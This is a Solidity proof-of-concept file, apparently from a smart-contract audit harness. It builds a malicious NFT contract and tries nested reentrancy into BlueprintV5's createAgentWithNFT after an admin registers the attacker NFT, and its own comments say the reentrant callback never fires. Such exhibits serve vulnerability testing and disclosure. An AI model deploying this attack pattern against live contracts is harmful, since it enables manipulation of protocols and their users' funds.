// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReentrantNFT_9112_L01_r1 {
    BlueprintV5 public bp;
    bytes32 public pid;
    uint256 public depth;
    uint256 public maxDepth;

    constructor(BlueprintV5 _bp, bytes32 _pid, uint256 _max) {
        bp = _bp;
        pid = _pid;
        maxDepth = _max;
    }

    // Called via STATICCALL by checkNFTOwnership; returns this contract as owner.
    function ownerOf(uint256) external view returns (address) {
        return address(this);
    }

    // Would only fire if the protocol transferred the NFT; it never does.
    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (depth < maxDepth) {
            depth++;
            bp.createAgentWithNFT(pid, "proposal", address(0), "https://x", 1);
        }
        return this.onERC721Received.selector;
    }

    function attack() external {
        bp.createAgentWithNFT(pid, "proposal", address(0), "https://x", 1);
    }
}

contract Exploit_9112_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        ReentrantNFT_9112_L01_r1 nft = new ReentrantNFT_9112_L01_r1(blueprint, projectId, 3);
        address attacker = address(nft);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin configures the attacker-controlled NFT contract.
        blueprint.setNFTContractAddress(attacker);

        // Attacker triggers the (attempted) nested reentrancy.
        nft.attack();

        (, , bytes32[] memory reqs) = blueprint.getProjectInfo(projectId);
        assertGt(reqs.length, 1, "reentrancy did not create multiple deployment requests");
    }
}
